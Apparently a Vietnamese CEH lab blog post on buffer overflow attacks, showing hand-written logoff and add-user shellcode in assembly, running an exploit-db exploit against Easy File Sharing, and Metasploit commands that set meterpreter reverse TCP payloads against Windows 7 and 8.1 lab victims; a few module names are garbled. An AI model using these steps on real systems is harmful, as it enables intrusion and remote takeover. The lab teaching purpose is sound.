---
title: "BUFFER OVERFLOW"
date: 2020-06-17
categories: 
  - "ceh"
coverImage: "image-93.png"
---

1. **Gioi thieu**
2. App

B1: lap trinh

B2: Bien dich

B3: Thuc thi

Trang :labceh.com

User: user

Pass:hello

**C**huan bi: Tan cong File sharing bang shell code.

Chuan bi:

1\. Python 2.7

2\. Vulnerability: Easy File sharing (www.sharing-file.com)

3\. Payload: exploit-db.com

(\\\\192.168.16.15\\share)

\=> exploit: cmd

        cd \\

        cd python27

        test.py <IP> 80

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

Writing shellcode: Logoff

Chuan bi:

1\. C++

2\. Cygwin

        - Local Directory (Not Internet)     

        - Devel: binutils, nasm

Shellcode:

B1: Searching: API shutdown/logoff + Address

        - API: ExitWindowsEx(UINT uflags, DWORD reason)

        - Address:

               + Compile: arwin.c -> arwin.exe

               (Module 5: -Inclass-\\Bufferoverflow-ANI.zip -> extract: c:\\)

               + cmd: c:\\>arwin.exe user32.dll ExitWindowsEx -> 0x77d89e6d

B2: Writing shellcode:

        - Open cygwin Terminal

        - Create file: C:\\cygwin\\Home\\Administrator\\shell.asm

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

        xor ebx,ebx

        push ebx

        push ebx

        mov ebx,0x77d89e6d

        call ebx

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

        - Compile:

               nasm -f elf shell.asm          --> shell.o

               ld -o shell shell.o            --> shell

        - Extract shell:

               objdump -d shell  or Module 6\\ Reverse Engineering\\010editor

- F:\\Others\\C++

![](images/image-41.png)

![](images/image-42.png)

F:\\Others\\Cygwin

![](images/image-43.png)

![](images/image-44.png)

![](images/image-45.png)

![](images/image-46.png)

Cai python. Ta co the vao trang chu python de download ve.

![](images/image-47.png)

![](images/image-48.png)

![](images/image-49.png)

![](images/image-50.png)

Tien hanh: truoc tien ta vao trang

![](images/image-51.png)

![](images/image-52.png)

![](images/image-53.png)

![](images/image-54.png)

**Ta se download ve test thu. Tren may victim sau khi download ve va cau hinh nhu ben duoi**

![](images/image-55.png)

![](images/image-56.png)

NHU VAY TREN MAY VICTIM DA MO DC CALC ROI.

![](images/image-57.png)

**Tiep theo ta se tuy bien chung, ta se kich hoat dich vu logoff may victim.**

**B1: Z:\\E\\05. System Hacking\\- InClass -\\BufferOverflow-ANI**

![](images/image-58.png)

**GIAI NE XONG CHAY CRWIN.C**

![](images/image-59.png)

![](images/image-60.png)

![](images/image-61.png)

**SAU KHI XONG VA COPY CHUNG VAO O C:\\ GOC ,CHUNG TA SEARCH GOOGLE LENH LOGOFF API , TIM HIEU CHUNG CHO CHUNG TA LAM NHUNG DONG TAC NAO.**

![](images/image-62.png)

![](images/image-63.png)

![](images/image-64.png)

**CHAY LENH CDM MO FILE ARWIN.EXE DE LAY THONG SO LENH LOGOFF TREN MAY TINH WIN 7 NAM THU MUC NAO, VA CO THAM SO BAO NHIEU DE CHUNG TA CRWIN DOI SANG HEC**

![](images/image-65.png)

![](images/image-66.png)

\- Create file: C:\\cygwin\\Home\\Administrator\\logoff.asm

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

        xor ebx,ebx

        push ebx

        push ebx

        mov ebx, 0x772306c7

        call ebx

![](images/image-67.png)

Chay a

\- Compile:

               nasm -f elf logoff.asm         --> logoff.o

               ld -o logoff logoff.o          --> logoff

               objdump -d logoff

![](images/image-68.png)

![](images/image-69.png)

<figure>

![](images/image-70.png)

<figcaption>

  

</figcaption>

</figure>

Dan vao notpad

![](images/image-71.png)

![](images/image-72.png)

![](images/image-73.png)

![](images/image-74.png)

![](images/image-75.png)

\- Extract shell:

               objdump -d shell  or Module 6\\ Reverse Engineering\\010editor

**LAB: Tan cong buffer overflow filesharing, tao user add group administrator:**

**B1: vao trang filesharing download, cai dat.**

![](images/image-76.png)

![](images/image-77.png)

B2: truy cap [https://www.exploit-db.com/](https://www.exploit-db.com/) search tu khoa file sharing double-click

![](images/image-78.png)

![](images/image-79.png)

![](images/image-80.png)

**B3: lay api windows bang arwin.exe voi tu khoa “Kernel32.dll WinExec”**

**E:\\05. System Hacking\\- InClass -\\BufferOverflow:**

**Extract File C:\\**

![](images/image-81.png)

![](images/image-82.png)

![](images/image-83.png)

Start -run -cmd

![](images/image-84.png)

![](images/image-85.png)

**And save:**

**Start run Cygwin Terminal:**

**Nhap 3 lenh: chuyen doi shell sang so Hex:**

               **_Nasm -f elf adduser.asm_**

            **_Ld -o adduser adduser.o          Objdump -d adduser_**

![](images/image-86.png)

E:\\06. Malware Threats\\- InClass - \\- Reverse Engineering -\\010Editor.exe. run

![](images/image-87.png)

![](images/image-88.png)

Start - run - notepad

![](images/image-89.png)

![](images/image-90.png)

![](images/image-91.png)

![](images/image-92.png)

![](images/image-93.png)

**Run file 39008.py and Start - Run - CMD**

![](images/image-94.png)

![](images/image-95.png)

**LAB: Tan cong win 8.1 loi SMB ”ms17\_101”**

**Chuan bi:**

- **May kali linux**
- **May win 8.1 (tao user : admin , pass: 123 )**

**Lenh: terminal**

**Msfconsole**

**_Search ms17\_101_**

**_Use exploit/windows/smb/ms17\_101\_eternalue\_win8_** **(loi smb tren win 8_)_**

**_Show options (_** **lenh kiem tra can lam nhung gi )**

**_Set RHOST <targer ip victim>_**

**_Set smb<user victim>_**

**_Set smb<pass victim>_**

**_Set payload windowns/x64/meterpreter/reverse\_tcp (_****kieu tan cong _)_**

**_Set LHOST<_****tager ip hacker_\>_**

**_Exploit (tien hanh tan cong)_**

**_Sysinfo (_kiem tra thong so may victim_)_**

![](images/image-96.png)

![](images/image-97.png)

![](images/image-98.png)

![](images/image-99.png)

![](images/image-100.png)

![](images/image-101.png)

![](images/image-102.png)

![](images/image-103.png)

![](images/image-104.png)

![](images/image-105.png)

![](images/image-106.png)

![](images/image-107.png)

![](images/image-108.png)

**METASPLOIT**

**Tan cong buffer overflow filesharing**

**run: msfconsole**

**search: search easyfile**

**Choose exploit: use exploits/windows/http/easyfilesharing\_post**

**Options: show options**

**set varibles: set RHOST 192.168.16.xx**

**shellcode: set payload windows/meterpreter/reverse\_tcp**

**show options**

**Chuan bi:**

- **May kali linux**
- **May win 7 (download file sharing va cai dat )**

**Tien hanh lab: may win 7 download file sharing va cai dat**

![](images/image-109.png)

![](images/image-110.png)

**Tren may hacker mo terminal:**

![](images/image-111.png)

![](images/image-112.png)

![](images/image-113.png)

![](images/image-114.png)

![](images/image-115.png)

![](images/image-116.png)

![](images/image-117.png)

![](images/image-118.png)

![](images/image-119.png)

![](images/image-120.png)

![](images/image-121.png)

![](images/image-122.png)

![](images/image-123.png)

![](images/image-124.png)

![](images/image-125.png)

![](images/image-126.png)

Nhu vay chung ta da khai thac dc loi filesharing tren kali linux
